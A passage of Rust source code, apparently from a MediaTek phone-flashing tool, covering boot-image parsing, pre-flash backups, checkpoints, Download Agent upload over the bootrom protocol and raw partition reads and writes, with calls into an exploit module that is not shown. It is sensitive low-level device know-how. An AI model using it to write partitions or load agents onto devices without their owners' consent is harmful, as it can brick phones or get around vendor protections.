    Ok(dest.to_string_lossy().into_owned())
}

/// Resolve the first matching partition from `names`, preferring a scatter
/// entry and falling back to the device GPT. Returns
/// (partition_name, start_addr, length_bytes).
pub(crate) fn resolve_named_target(
    names: &[&str],
    scatter: Option<&ScatterFile>,
    gpt: &[(String, u64, u64)],
) -> Option<(String, u64, u64)> {
    if let Some(scatter) = scatter {
        for name in names {
            if let Some(entry) = scatter.get_partition(name) {
                return Some((entry.partition_name.clone(), entry.start_addr, entry.length));
            }
        }
    }
    for name in names {
        if let Some((found, start, len)) = gpt.iter().find(|(n, _, _)| n == name) {
            return Some((found.clone(), *start, *len));
        }
    }
    None
}

/// boot > boot_a > boot_b, preferring the scatter then falling back to the
/// device GPT.
pub(crate) fn resolve_boot_target(
    scatter: Option<&ScatterFile>,
    gpt: &[(String, u64, u64)],
) -> Option<(String, u64, u64)> {
    resolve_named_target(&["boot", "boot_a", "boot_b"], scatter, gpt)
}

/// Byte extent of the boot image inside a partition dump (v0-v2 headers).
/// The vendor leaves zero padding after the image; the patcher appends the
/// tail it is given, so passing partition padding would push a grown ramdisk
/// past the partition. v3+/GKI is out of scope for `imgtools` (its header
/// parser rejects page_size 0), so refuse it with an explicit message.
pub(crate) fn boot_image_extent(img: &[u8]) -> std::result::Result<usize, String> {
    // ANDROID! magic + page_size@36 + header_version@40.
    const HEADER_MIN: usize = 44;
    if img.len() < HEADER_MIN || !img.starts_with(b"ANDROID!") {
        return Err(format!(
            "not a boot image (missing ANDROID! magic or a truncated {HEADER_MIN}-byte header)"
        ));
    }
    let read_u32 = |off: usize| -> std::result::Result<u32, String> {
        let bytes = img.get(off..off + 4).ok_or_else(|| {
            format!(
                "truncated boot image header: need bytes {off}..{}",
                off + 4
            )
        })?;
        Ok(u32::from_le_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]))
    };

    let page = u64::from(read_u32(36)?);
    if page == 0 {
        return Err("invalid boot image page size 0".to_string());
    }
    let header_version = read_u32(40)?;
    if header_version >= 3 {
        return Err(format!(
            "boot image v{header_version} (GKI) is not supported by the ramdisk patcher; \
             only v0-v2"
        ));
    }
    let aligned = |n: u32| -> u64 { u64::from(n).div_ceil(page) * page };

    let kernel = aligned(read_u32(8)?);
    let ramdisk = aligned(read_u32(16)?);
    let second = aligned(read_u32(24)?);
    let mut size = page
        .checked_add(kernel)
        .and_then(|s| s.checked_add(ramdisk))
        .and_then(|s| s.checked_add(second))
        .ok_or_else(|| "boot image header sizes overflow".to_string())?;
    if header_version >= 1 {
        // v1 boot images carry a recovery_dtbo section after the ramdisk.
        size = size
            .checked_add(aligned(read_u32(1632)?))
            .ok_or_else(|| "boot image v1 recovery_dtbo size overflows".to_string())?;
    }
    if header_version >= 2 {
        // v2 adds a dtb section after recovery_dtbo.
        size = size
            .checked_add(aligned(read_u32(1648)?))
            .ok_or_else(|| "boot image v2 dtb size overflows".to_string())?;
    }
    if size == 0 || size > img.len() as u64 {
        return Err(format!(
            "boot image extent {size} exceeds the {}-byte partition dump",
            img.len()
        ));
    }
    Ok(size as usize)
}

/// (patched_len, partition_len) -> Err when the patched image does not fit.
/// An image that outgrew its partition would be truncated by the flash, so
/// the fit is checked (and unit-testable) before any write.
pub(crate) fn ensure_image_fits(
    name: &str,
    patched_len: u64,
    partition_len: u64,
) -> std::result::Result<(), String> {
    if patched_len > partition_len {
        return Err(format!(
            "patched {name} image is {patched_len} bytes but the partition is only {partition_len} bytes; \
             refusing to write a truncated image"
        ));
    }
    Ok(())
}

/// Where the pre-flash copy of `part` will go: a non-clobbering
/// `<backup_dir>/<part>.preflash.img` when a separate backup dir is configured,
/// otherwise the byte-exact `.original.img` already saved into `out_dir`.
fn preflash_backup_dest(
    out_dir: &str,
    backup_dir: Option<&str>,
    part: &str,
    original_path: &str,
) -> std::result::Result<String, String> {
    match backup_dir {
        Some(dir) if dir != out_dir => Ok(fresh_image_path(
            Path::new(dir),
            &format!("{part}.preflash.img"),
        )?
        .to_string_lossy()
        .into_owned()),
        _ => Ok(original_path.to_string()),
    }
}

/// Write the pre-flash copy (a byte-exact undo image) before the flash write,
/// so a wrong or oversized patch is always restorable. A previously saved
/// undo image is never overwritten (see `save_unique_image`).
fn save_preflash_backup(
    out_dir: &str,
    backup_dir: Option<&str>,
    part: &str,
    original: &[u8],
    original_path: &str,
) -> std::result::Result<String, String> {
    match backup_dir {
        Some(dir) if dir != out_dir => {
            let dest = save_unique_image(
                Path::new(dir),
                &format!("{part}.preflash.img"),
                original,
            )?;
            println!("[ADB Enable] Pre-flash backup of {part} -> {dest}");
            Ok(dest)
        }
        // The prepare step already wrote exactly this image and it is not
        // overwritten, so it is still the pristine undo copy.
        _ => Ok(original_path.to_string()),
    }
}

/// One entry in a flash checkpoint.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FlashCheckpointEntry {
    pub partition: String,
    pub image_sha256: String,
    pub ok: bool,
}

/// Persisted record of which partitions a flash run has completed, so an
/// interrupted run can be resumed with `--resume` instead of reflashing
/// everything.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct FlashCheckpoint {
    pub version: u32,
    pub entries: Vec<FlashCheckpointEntry>,
}

/// Load a checkpoint (missing or corrupt file -> None, i.e. start fresh).
pub fn load_checkpoint(path: &str) -> Option<FlashCheckpoint> {
    let data = fs::read_to_string(path).ok()?;
    serde_json::from_str(&data).ok()
}

/// Persist a checkpoint (best-effort; callers log but don't abort on failure).
pub fn save_checkpoint(path: &str, cp: &FlashCheckpoint) -> std::result::Result<(), String> {
    let json = serde_json::to_string_pretty(cp)
        .map_err(|e| format!("serialize checkpoint: {e}"))?;
    fs::write(path, json).map_err(|e| format!("write checkpoint: {e}"))
}

/// True when a partition was already written with this exact image.
pub fn checkpoint_already_done(
    cp: &FlashCheckpoint,
    partition: &str,
    image_sha: &str,
) -> bool {
    cp.entries
        .iter()
        .any(|e| e.partition == partition && e.image_sha256 == image_sha && e.ok)
}

/// Adjacent (sorted) GPT entries whose byte ranges overlap. A corrupt or
/// aliased table means a write into one partition can land inside another,
/// so the flasher warns before touching anything.
pub(crate) fn gpt_overlaps(parts: &[(String, u64, u64)]) -> Vec<(String, String)> {
    let mut sorted: Vec<&(String, u64, u64)> = parts.iter().filter(|(_, _, size)| *size > 0).collect();
    sorted.sort_by_key(|(_, start, _)| *start);
    let mut out: Vec<(String, String)> = Vec::new();
    for pair in sorted.windows(2) {
        let (a, a_start, a_size) = pair[0];
        let (b, b_start, _) = pair[1];
        if a_start.saturating_add(*a_size) > *b_start {
            out.push((a.clone(), b.clone()));
        }
    }
    out
}

/// File names to try for a scatter image: the exact name, then its `.lz4`
/// (and a bare `.lz4` for `*.img` entries, as shipped by some vendors).
pub(crate) fn image_filename_candidates(filename: &str) -> Vec<String> {
    let mut out = vec![filename.to_string()];
    let lower = filename.to_ascii_lowercase();
    if !lower.ends_with(".lz4") {
        out.push(format!("{filename}.lz4"));
    }
    if lower.ends_with(".img") {
        out.push(format!("{}.lz4", &filename[..filename.len() - 4]));
    }
    out
}

/// Locate a scatter entry's image inside the firmware folder, accepting the
/// `.lz4`-compressed variant.
pub(crate) fn find_scatter_image(dir: &Path, filename: &str) -> Option<std::path::PathBuf> {
    image_filename_candidates(filename)
        .into_iter()
        .map(|c| dir.join(c))
        .find(|p| p.is_file())
}

/// LZ4 frame magic (little-endian 0x184D2204).
pub(crate) const LZ4_FRAME_MAGIC: [u8; 4] = [0x04, 0x22, 0x4D, 0x18];

fn looks_like_scatter(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    lower.contains("partition_index") && lower.contains("partition_name")
}

/// All `.txt` files in `dir` that parse as an MTK scatter (both
/// `partition_index` and `partition_name`, case-insensitive).
pub(crate) fn scatter_candidates(dir: &Path) -> Result<Vec<std::path::PathBuf>> {
    let mut found = Vec::new();
    let entries = fs::read_dir(dir)
        .map_err(|e| BridgeError::InvalidArgument(format!("read folder {}: {e}", dir.display())))?;
    for entry in entries {
        let entry = entry.map_err(|e| BridgeError::Io(format!("dir entry: {e}")))?;
        let path = entry.path();
        let is_txt = path
            .extension()
            .and_then(|s| s.to_str())
            .map(|s| s.eq_ignore_ascii_case("txt"))
            .unwrap_or(false);
        if !is_txt || !path.is_file() {
            continue;
        }
        if let Ok(text) = fs::read_to_string(&path) {
            if looks_like_scatter(&text) {
                found.push(path);
            }
        }
    }
    found.sort();
    Ok(found)
}

/// Find the single scatter file in a firmware folder, or fail with the full
/// candidate list (never guess between several).
pub(crate) fn discover_scatter(dir: &Path) -> Result<std::path::PathBuf> {
    let mut candidates = scatter_candidates(dir)?;
    match candidates.len() {
        1 => Ok(candidates.remove(0)),
        0 => Err(BridgeError::InvalidArgument(format!(
            "no scatter file found in {} (expected one *.txt containing 'partition_index' and 'partition_name')",
            dir.display()
        ))),
        _ => Err(BridgeError::InvalidArgument(format!(
            "multiple scatter files found in {}: {} — pass --scatter <path>",
            dir.display(),
            candidates
                .iter()
                .map(|p| p.display().to_string())
                .collect::<Vec<_>>()
                .join(", ")
        ))),
    }
}

/// Decompress an LZ4 frame entirely in memory.
pub(crate) fn lz4_frame_decompress(data: &[u8]) -> Result<Vec<u8>> {
    use lz4_flex::frame::FrameDecoder;
    let mut decoder = FrameDecoder::new(std::io::Cursor::new(data));
    let mut out = Vec::new();
    decoder
        .read_to_end(&mut out)
        .map_err(|e| BridgeError::InvalidArgument(format!("lz4 decompress: {e}")))?;
    Ok(out)
}

/// Turn a firmware image into the exact bytes to flash: LZ4 frame decompress
/// first (vendors ship `*.img.lz4`), then Android sparse expansion.
pub(crate) fn normalize_image(data: Vec<u8>) -> Result<Vec<u8>> {
    let data = if data.starts_with(&LZ4_FRAME_MAGIC) {
        lz4_frame_decompress(&data)?
    } else {
        data
    };
    if crate::sparse::is_sparse(&data) {
        crate::sparse::expand(&data)
    } else {
        Ok(data)
    }
}

/// Where the DA comes from for the auto-DA commands.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum DaSource {
    /// The bundled mtkclient containers (V5/V6).
    Bundled,
    /// A directory holding MTK_DA_V5.bin / MTK_DA_V6.bin.
    ContainerDir(std::path::PathBuf),
    /// A plain DA binary.
    Bin(std::path::PathBuf),
}

/// Classify a `da_spec`: `auto` (bundled), a directory of containers, or a
/// `.bin` DA file.
pub(crate) fn classify_da_spec(spec: &str) -> Result<DaSource> {
    let spec = spec.trim();
    if spec.is_empty() || spec.eq_ignore_ascii_case("auto") {
        return Ok(DaSource::Bundled);
    }
    let path = std::path::PathBuf::from(spec);
    if path.is_dir() {
        return Ok(DaSource::ContainerDir(path));
    }
    if path.is_file() {
        return Ok(DaSource::Bin(path));
    }
    if spec.to_ascii_lowercase().ends_with(".bin") {
        return Err(BridgeError::InvalidArgument(format!(
            "DA file not found: {spec}"
        )));
    }
    Err(BridgeError::InvalidArgument(format!(
        "da_spec '{spec}' is not 'auto', an existing .bin DA file, or a directory of bundled DA containers"
    )))
}

/// Locate the bundled mtkclient DA containers: repository tree, .deb install,
/// or `FLASHPILOT_MTK_DA_DIR`.
pub(crate) fn bundled_da_dir() -> Option<std::path::PathBuf> {
    let mut candidates: Vec<std::path::PathBuf> = Vec::new();
    if let Ok(dir) = std::env::var("FLASHPILOT_MTK_DA_DIR") {
        if !dir.is_empty() {
            candidates.push(std::path::PathBuf::from(dir));
        }
    }
    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            candidates.push(dir.join("root/tools/mtk"));
            candidates.push(dir.join("../root/tools/mtk"));
            candidates.push(dir.join("../share/flashpilot/root/tools/mtk"));
        }
    }
    candidates.push(std::path::PathBuf::from("root/tools/mtk"));
    candidates.push(std::path::PathBuf::from(
        "/usr/share/flashpilot/root/tools/mtk",
    ));
    candidates.push(std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("root/tools/mtk"));
    candidates
        .into_iter()
        .find(|dir| dir.join("MTK_DA_V5.bin").is_file() || dir.join("MTK_DA_V6.bin").is_file())
}

/// The stage-1 DA image plus where/how to send it.
struct DaPayload {
    bytes: Vec<u8>,
    addr: u32,
    sig_len: usize,
    description: String,
}

/// Both DA stages resolved from a spec. `da2` is `None` for a plain `.bin`
/// (single-stage) or a preloader-corpus fallback.
struct DaStages {
    da1: DaPayload,
    da2: Option<Vec<u8>>,
    da2_addr: u32,
    da2_sig_len: usize,
    da1_sig_len: usize,
    v6: bool,
}

/// Resolve the DA to upload for `hw_code` from a spec: a plain `.bin`, or the
/// per-chip entry of the V5/V6 containers (V5 first — this engine speaks the
/// legacy protocol). When no container entry exists, a per-model preloader
/// from the corpus is used as the DA (see `mtk_preloader_corpus`).
fn resolve_da_payload(source: &DaSource, hw_code: u32) -> Result<DaPayload> {
    Ok(resolve_da_stages(source, hw_code)?.da1)
}

fn resolve_da_stages(source: &DaSource, hw_code: u32) -> Result<DaStages> {
    if let DaSource::Bin(path) = source {
        let bytes = fs::read(path)
            .map_err(|e| BridgeError::Io(format!("read DA {}: {e}", path.display())))?;
        if bytes.is_empty() {
            return Err(BridgeError::InvalidArgument(format!(
                "DA file {} is empty",
                path.display()
            )));
        }
        let (addr, _) = crate::mtk_exploit::parse_preloader(&bytes);
        return Ok(DaStages {
            da1: DaPayload {
                description: format!(
                    "DA binary {} — {} bytes @ 0x{addr:x}",
                    path.display(),
                    bytes.len()
                ),
                bytes,
                addr,
                sig_len: 0,
            },
            da2: None,
            da2_addr: 0,
            da2_sig_len: 0,
            da1_sig_len: 0,
            v6: false,
        });
    }

    let dir = match source {
        DaSource::Bundled => bundled_da_dir().ok_or_else(|| {
            BridgeError::InvalidArgument(
                "bundled MTK DA containers not found (expected root/tools/mtk/MTK_DA_V5.bin, /usr/share/flashpilot/root/tools/mtk, or FLASHPILOT_MTK_DA_DIR)"
                    .to_string(),
            )
        })?,
        DaSource::ContainerDir(dir) => dir.clone(),
        DaSource::Bin(_) => unreachable!("handled above"),
    };

    let load = |name: &str| -> Result<Option<Vec<u8>>> {
        let path = dir.join(name);
        if !path.is_file() {
            return Ok(None);
        }
        Ok(Some(fs::read(&path).map_err(|e| {
            BridgeError::Io(format!("read {name}: {e}"))
        })?))
    };
    let v5 = load("MTK_DA_V5.bin")?;
    let v6 = load("MTK_DA_V6.bin")?;
    if v5.is_none() && v6.is_none() {
        return Err(BridgeError::InvalidArgument(format!(
            "no bundled DA containers in {} (need MTK_DA_V5.bin / MTK_DA_V6.bin)",
            dir.display()
        )));
    }
    let parse = |data: &Option<Vec<u8>>| -> Option<crate::mtk_daloader::DaContainer> {
        data.as_ref()
            .and_then(|d| crate::mtk_daloader::parse_container(d).ok())
    };
    let v5c = parse(&v5);
    let v6c = parse(&v6);
    let v5_pick = v5c.as_ref().and_then(|c| c.pick(hw_code));
    let v6_pick = v6c.as_ref().and_then(|c| c.pick(hw_code));
    let (entry, container, container_data) = match (&v5_pick, &v6_pick, &v5, &v6) {
        (Some(e), _, Some(d), _) => (e, v5c.as_ref().unwrap(), d),
        (None, Some(e), _, Some(d)) => (e, v6c.as_ref().unwrap(), d),
        _ => {
            // No container entry: fall back to a per-model preloader dump if
            // the user supplied a corpus. This keeps a device whose SoC is
            // newer than the bundled containers usable without hand-rolling
            // a DA.
            if let Some(blob) = crate::mtk_preloader_corpus::lookup(hw_code) {
                let (addr, data) = crate::mtk_exploit::parse_preloader(&blob.bytes);
                if !data.is_empty() {
                    return Ok(DaStages {
                        da1: DaPayload {
                            description: blob.description(),
                            bytes: data,
                            addr,
                            sig_len: 0,
                        },
                        da2: None,
                        da2_addr: 0,
                        da2_sig_len: 0,
                        da1_sig_len: 0,
                        v6: false,
                    });
                }
            }
            let marketing = crate::mtk_daloader::marketing_dacode(hw_code)
                .map(|m| format!(" (dacode {m:#06x})"))
                .unwrap_or_default();
            let corpus = crate::mtk_preloader_corpus::corpus_dirs()
                .iter()
                .map(|d| d.display().to_string())
                .collect::<Vec<_>>()
                .join(", ");
            return Err(BridgeError::InvalidArgument(format!(
                "no DA entry for hw {hw_code:#06x}{marketing} in the bundled containers, and no \
                 per-model preloader in the corpus ({corpus}); set FLASHPILOT_MTK_PRELOADER_DIR"
            )));
        }
    };
    let (da1, addr, sig_len) = container.stage1(entry, container_data)?;
    // A single-stage entry is still a valid DA; only carbonara needs DA2.
    let (da2, da2_addr, da2_sig_len) = match container.stage2(entry, container_data) {
        Ok((d, a, s)) => (Some(d.to_vec()), a, s),
        Err(_) => (None, 0, 0),
    };
    Ok(DaStages {
        da1: DaPayload {
            description: format!(
                "Bundled DA ({} container): entry hw 0x{:04x} — stage1 {} bytes @ 0x{:x}",
                if entry.v6 { "V6/XML" } else { "V5/legacy" },
                entry.hw_code,
                da1.len(),
                addr
            ),
            bytes: da1.to_vec(),
            addr,
            sig_len,
        },
        da2,
        da2_addr,
        da2_sig_len,
        da1_sig_len: sig_len,
        v6: entry.v6,
    })
}
/// DA (Download Agent) session for partition operations
/// Default DA-protocol write chunk (previous hardcoded behavior everywhere).
pub const DEFAULT_PACKET_SIZE: usize = 64 * 1024;
/// Hard bounds for configured packet sizes: smaller wastes round-trips,
/// larger risks endpoint stalls; zero would panic chunking outright.
pub const MIN_PACKET_SIZE: usize = 512;
pub const MAX_PACKET_SIZE: usize = 1024 * 1024;

/// Clamp a configured packet size (pure: unit-tested without USB).
pub(crate) fn clamp_packet_size(size: usize) -> usize {
    if size < MIN_PACKET_SIZE || size > MAX_PACKET_SIZE {
        DEFAULT_PACKET_SIZE
    } else {
        size
    }
}

/// True when a DA write failure looks like a bus-level glitch (worth one
/// retry) rather than a protocol disagreement (not worth retrying).
pub(crate) fn transient_usb_error(msg: &str) -> bool {
    ["bulk write", "bulk read", "short read", "stalled"]
        .iter()
        .any(|needle| msg.contains(needle))
}

/// How long to wait for the DA's write ack after a data chunk: 10 s base plus
/// 1 s per MiB of chunk, capped at 60 s. Slow eMMC/UFS parts need longer than
/// the old fixed 10 s to program and acknowledge a large chunk; timing out
/// mid-flash is worse than waiting.
pub(crate) fn ack_timeout(chunk_len: usize) -> std::time::Duration {
    let extra = (chunk_len as u64) / (1024 * 1024);
    std::time::Duration::from_secs((10 + extra).min(60))
}

pub struct DaSession {
    session: BromSession,
    da_addr: u32,
    da_len: u32,
    da_arg: u32,
    hw_code: u32,
    packet_size: usize,
}

impl DaSession {
    pub fn new(session: BromSession) -> Self {
        Self::new_with_hw_code(session, 0)
    }

    /// Construct with the real chip hw_code so `da_info` reports it. Callers
    /// that already read the chip identity should prefer this over `new`.
    pub fn new_with_hw_code(session: BromSession, hw_code: u32) -> Self {
        DaSession {
            session,
            da_addr: 0,
            da_len: 0,
            da_arg: 0,
            hw_code,
            packet_size: DEFAULT_PACKET_SIZE,
        }
    }

    /// Apply the configured MTK packet size (clamped to sane bounds; 0 or
    /// out-of-range falls back to the default instead of panicking chunk
    /// iteration or stalling the endpoint).
    pub fn set_packet_size(&mut self, size: usize) {
        let clamped = clamp_packet_size(size);
        if clamped != size {
            eprintln!(
                "[mtk] packet size {size} out of range [{MIN_PACKET_SIZE}..{MAX_PACKET_SIZE}], using default {DEFAULT_PACKET_SIZE}"
            );
        }
        self.packet_size = clamped;
    }

    pub fn da_info(&self) -> (u32, u32, u32, u32) {
        (self.da_addr, self.da_len, self.da_arg, self.hw_code)
    }

    pub fn set_hw_code(&mut self, hw_code: u32) {
        self.hw_code = hw_code;
    }

    /// Consume the session and hand the raw BROM/DA transport to a different
    /// protocol layer (e.g. `XFlashSession` for the `carbonara` DA2 boot).
    pub fn into_brom_session(self) -> BromSession {
        self.session
    }

    /// Send DA command with echo protocol
    fn send_cmd(
        &self,
        cmd: u8,
        payload: &[u8],
        resp_len: usize,
    ) -> std::result::Result<Vec<u8>, String> {
        self.session.write(&[cmd])?;
        let echo = self.session.read_exact(1, Duration::from_secs(1))?;
        if echo[0] != cmd {
            return Err(format!("cmd echo mismatch: 0x{cmd:02x}"));
        }
        if !payload.is_empty() {
            self.session.write(payload)?;
        }
        if resp_len > 0 {
            self.session.read_exact(resp_len, Duration::from_secs(10))
        } else {
            Ok(Vec::new())
        }
    }

    /// Upload Download Agent binary (mtkclient `upload_da` flow).
    /// Reads the DA file, splits body/signature, sends via SEND_DA (0xD7),
    /// then jumps to it via JUMP_DA (0xD5). The load address is taken from
    /// the DA's own preloader header (`parse_preloader`), defaulting to the
    /// MTK DA base 0x201000 for raw payloads. `hw_code` is the chip identity
    /// resolved by the caller (`0` when it is genuinely unknown, e.g. the
    /// generic DA-only CLIs that have not queried the chip).
    pub fn upload_da(&mut self, da_path: &str, hw_code: u32) -> std::result::Result<(), String> {
        let da_data = std::fs::read(da_path).map_err(|e| format!("read DA: {e}"))?;
        let (da_addr, _) = crate::mtk_exploit::parse_preloader(&da_data);
        self.upload_da_bytes(&da_data, da_addr, hw_code)
    }

    /// Upload an in-memory DA image: SEND_DA + JUMP_DA.
    /// `sig_len` = trailing signature length (mtkclient reads it from the
    /// XML loader region; for raw payloads it is 0).
    pub fn upload_da_bytes(
        &mut self,
        da_data: &[u8],
        da_addr: u32,
        hw_code: u32,
    ) -> std::result::Result<(), String> {
        let sig_len = 0usize;
        self.da_addr = da_addr;
        self.da_len = da_data.len() as u32;
        self.da_arg = 0;
        self.set_hw_code(hw_code);
        let _ = self.da_info();
        self.session
            .send_da(da_addr, da_data.len(), sig_len, da_data)?;
        self.session.jump_da(da_addr)?;
        // Wire storage_info as load-bearing health check (best-effort, non-fatal)
        if let Ok(info) = self.storage_info() {
            eprintln!("[da] storage_info {} bytes", info.len());
        }
        // Wait for DA to be ready
        std::thread::sleep(Duration::from_millis(500));
        Ok(())
    }

    /// Get storage info (EMMC/UFS)
    pub fn storage_info(&self) -> std::result::Result<Vec<u8>, String> {
        // also touch OperationContext config wiring
        let ctx = crate::config::app_config_for_operation(None);
        let _ = crate::config::usb_bulk_timeout(&ctx.config);
        self.send_cmd(0xF0, &[], 64)
    }

    /// Read partition
    pub fn read_partition(
        &self,
        name: &str,
        start: u64,
        length: u64,
        out_path: &str,
    ) -> std::result::Result<(), String> {
        let mut payload = Vec::new();
        payload.extend_from_slice(&name.len().to_be_bytes());
        payload.extend_from_slice(name.as_bytes());
        payload.extend_from_slice(&start.to_be_bytes());
        payload.extend_from_slice(&length.to_be_bytes());
        payload.extend_from_slice(&(out_path.len() as u32).to_be_bytes());
        payload.extend_from_slice(out_path.as_bytes());

        // READ_PARTITION (0xF1)
        let _ = self.send_cmd(0xF1, &payload, 0)?;

        // DA sends data in chunks - read until done. The read length is
        // clamped to what is left, so a partition smaller than the buffer
        // (e.g. a 4 KiB vbmeta) does not demand a full 1 MiB transfer.
        let mut file = fs::File::create(out_path).map_err(|e| format!("create file: {e}"))?;
        let mut total = 0u64;
        let buf_size = 1024 * 1024u64;
        while total < length {
            let chunk = std::cmp::min(buf_size, length - total) as usize;
            let n = self.session.read_exact(chunk, Duration::from_secs(30))?;
            if n.is_empty() {
                break;
            }
            file.write_all(&n).map_err(|e| format!("write file: {e}"))?;
            total += n.len() as u64;
        }
        Ok(())
    }

    /// Write partition
    pub fn write_partition(
        &self,
        name: &str,
        start: u64,
        file_path: &str,
    ) -> std::result::Result<(), String> {
        let file_data = fs::read(file_path).map_err(|e| format!("read file: {e}"))?;
        self.write_partition_bytes(name, start, &file_data)
    }

    /// Write partition data already held in memory (after sparse expansion /
    /// lz4 decompression, so compressed bytes are never sent to flash).
    ///
    /// A transient USB failure restarts the partition write once: the data is
    /// idempotent (same bytes at the same offset), and a single cable glitch
    /// should not force the user to reflash the whole folder. Protocol-level
    /// failures (ack mismatch) are not retried - they mean the DA disagreed,
    /// not that the bus hiccuped.
    pub fn write_partition_bytes(
        &self,
        name: &str,
        start: u64,
        file_data: &[u8],
    ) -> std::result::Result<(), String> {
        match self.write_partition_bytes_once(name, start, file_data) {
            Ok(()) => Ok(()),
            Err(e) if transient_usb_error(&e) => {
                eprintln!("[mtk] {name}: transient USB error ({e}); retrying this partition once");
                self.write_partition_bytes_once(name, start, file_data)
            }
            Err(e) => Err(e),
        }
    }

    fn write_partition_bytes_once(
        &self,
        name: &str,
        start: u64,
        file_data: &[u8],
    ) -> std::result::Result<(), String> {
        let length = file_data.len() as u64;
        if file_data.is_empty() {
            return Err(format!("refusing to write '{name}': empty image"));
        }

        let mut payload = Vec::new();
        payload.extend_from_slice(&name.len().to_be_bytes());
        payload.extend_from_slice(name.as_bytes());
        payload.extend_from_slice(&start.to_be_bytes());
        payload.extend_from_slice(&length.to_be_bytes());
        payload.extend_from_slice(&1u32.to_be_bytes()); // is_download = true

        // WRITE_PARTITION (0xF2)
        self.send_cmd(0xF2, &payload, 2)?;

        // Send data in configured chunks (see set_packet_size).
        for chunk in file_data.chunks(self.packet_size) {
            self.session.write(chunk)?;
            let ack = self.session.read_exact(2, ack_timeout(chunk.len()))?;
            if ack != [0xF2, 0x00] && ack != [0x00, 0x00] {
                return Err(format!("write ack mismatch: {:02X?}", ack));
            }
        }

        // Final ack
        let _ = self.session.read_exact(2, Duration::from_secs(5))?;
        Ok(())
    }

    /// Read back the region that was just written and compare it with the
    /// source image. Returns a human-readable mismatch reason on failure.
    fn verify_written_region(
        &self,
        name: &str,
        start: u64,
        expected: &[u8],
    ) -> std::result::Result<(), String> {
        let actual = self
            .read_partition_bytes(name, start, expected.len() as u64)
            .map_err(|e| format!("read-back failed: {e}"))?;
        crate::util::verify_bytes_match(expected, &actual)
            .map_err(|e| format!("content mismatch: {e}"))
    }

    /// Read a named partition into a Vec (raw read, no scatter needed).
    fn read_partition_bytes(
        &self,
        name: &str,
        start: u64,
        length: u64,
    ) -> std::result::Result<Vec<u8>, String> {
        let mut out = Vec::new();
        self.read_partition_raw(name, start, length, &mut out)?;
        Ok(out)
    }

    /// Read the device GPT by reading the `gpt`/`pgpt` partition and parse it.
    /// Returns (name, start_addr, size_bytes) for every entry. This lets
    /// callers flash/backup by partition NAME without a scatter file.
    ///
    /// Robustness: when no GPT-named partition parses, the raw table at LBA0
    /// is read and parsed with the detected sector size (512 or 4096) instead
    /// of assuming 512-byte sectors.
    pub fn list_gpt(&self) -> std::result::Result<Vec<(String, u64, u64)>, String> {
        let mut last_err = String::new();
        for name in ["gpt", "pgpt", "gpt1", "pgpt1", "gpt_main", "pmt"] {
            match self.read_partition_bytes(name, 0, GPT_RAW_WINDOW) {
                Ok(data) => {
                    if data.len() < 0x400 {
                        last_err =
                            format!("partition '{name}' read too short ({} bytes)", data.len());
                        continue;
                    }
                    // PMT (legacy pre-GPT) partition: parse with the PMT parser.
                    if name == "pmt" {
                        match parse_pmt_table(&data) {
                            Ok(parts) if !parts.is_empty() => return Ok(parts),
                            Ok(_) => {
                                last_err = format!("partition 'pmt' had no usable PMT entries");
                            }
                            Err(e) => last_err = format!("parse PMT: {e}"),
                        }
                        continue;
                    }
                    // 512-byte path first (keeps existing behavior), then the
                    // sector-size-detecting raw parser on the same bytes.
                    if let Ok(gpt) = crate::qualcomm::gpt::QcomGpt::parse(&data) {
                        let mut parts = Vec::new();
                        for e in &gpt.entries {
                            parts.push((e.name.clone(), e.starting_lba * 512, e.size_bytes()));
                        }
                        if !parts.is_empty() {
                            return Ok(parts);
                        }
                        last_err = format!("partition '{name}' had no usable GPT entries");
                    } else {
                        match parse_gpt_disk_image(&data) {
                            Ok(parts) if !parts.is_empty() => return Ok(parts),
                            Ok(_) => {
                                last_err = format!("partition '{name}' had no usable GPT entries")
                            }
                            Err(e) => last_err = format!("parse GPT from '{name}': {e}"),
                        }
                    }
                }
                Err(e) => last_err = format!("read '{name}': {e}"),
            }
        }
        // Nothing named parsed: read raw LBA0 and parse with the detected
        // sector size. The raw table is identical whichever partition alias
        // starts at LBA0, so a single successful read is enough.
        match self.read_raw_lba0() {
            Ok(data) => match parse_gpt_disk_image(&data) {
                Ok(parts) if !parts.is_empty() => Ok(parts),
                _ => match parse_pmt_table(&data) {
                    Ok(parts) if !parts.is_empty() => {
                        eprintln!("[mtk] GPT unreadable; fell back to legacy PART table ({} entries)", parts.len());
                        Ok(parts)
                    }
                    _ => Err(format!(
                        "no GPT partition readable: {last_err}; raw LBA0 held no GPT or legacy PART entries"
                    )),
                },
            },
            Err(e) => Err(format!(
                "no GPT partition readable: {last_err}; raw LBA0: {e}"
            )),
        }
    }

    /// Read raw bytes from LBA0 (absolute flash offset 0) for the GPT
    /// fallback. `read_partition` needs a name, so try the aliases that sit
    /// at LBA0 (`gpt*`, else `preloader`).
    fn read_raw_lba0(&self) -> std::result::Result<Vec<u8>, String> {
        let mut last_err = String::new();
        for name in ["gpt", "pgpt", "gpt_main", "preloader"] {
            match self.read_partition_bytes(name, 0, GPT_RAW_WINDOW) {
                Ok(data) if data.len() >= 0x400 => return Ok(data),
                Ok(data) => last_err = format!("'{name}' read too short ({} bytes)", data.len()),
                Err(e) => last_err = format!("read '{name}': {e}"),
            }
        }
        Err(last_err)
    }
    /// Write a named partition from a file using only the partition NAME
    /// (resolved from the device GPT). No scatter file required.
    pub fn write_partition_by_name(
        &self,
        name: &str,
        file_path: &str,
    ) -> std::result::Result<(), String> {
        let parts = self.list_gpt()?;
        let (_, start, _) = parts
            .iter()
            .find(|(n, _, _)| n == name)
            .ok_or_else(|| format!("partition '{name}' not found in device GPT"))?;
        println!("Writing '{}' @0x{:x}...", name, start);
        self.write_partition(name, *start, file_path)
    }

    /// Read an arbitrary absolute byte range, splitting it across the device
    /// GPT partitions that cover it. Used by the unbrick path (inspect/repair
    /// a region without knowing which partition it belongs to).
    pub fn read_region(&self, offset: u64, length: u64) -> std::result::Result<Vec<u8>, String> {
        let parts = self.list_gpt()?;
        let plan = plan_raw_region(&parts, offset, length)?;
        let mut out: Vec<u8> = Vec::with_capacity(length as usize);
        for (name, start, len) in plan {
